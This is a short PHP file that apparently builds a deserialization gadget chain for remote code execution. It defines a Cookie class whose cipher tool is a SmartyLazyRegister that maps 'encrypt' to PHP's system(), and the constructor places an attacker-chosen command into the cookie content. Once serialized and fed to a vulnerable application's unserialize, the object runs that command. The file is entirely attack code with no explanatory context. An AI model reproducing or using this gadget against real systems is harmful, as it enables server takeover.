<?php

class Cookie
{
    protected $_content;
    protected $_modified = true;
    protected $_allow_writing = true;
    protected $_salt = 'x';
    protected $_name = 'x';
    protected $_expire = 0;
    protected $cipherTool;

    public function __construct($command)
    {
        $this->_content = [$command . ' #' => 'x'];
        $this->cipherTool = new SmartyLazyRegister();
    }
}

class SmartyLazyRegister
{
    protected $registry = ['encrypt' => 'system'];
}
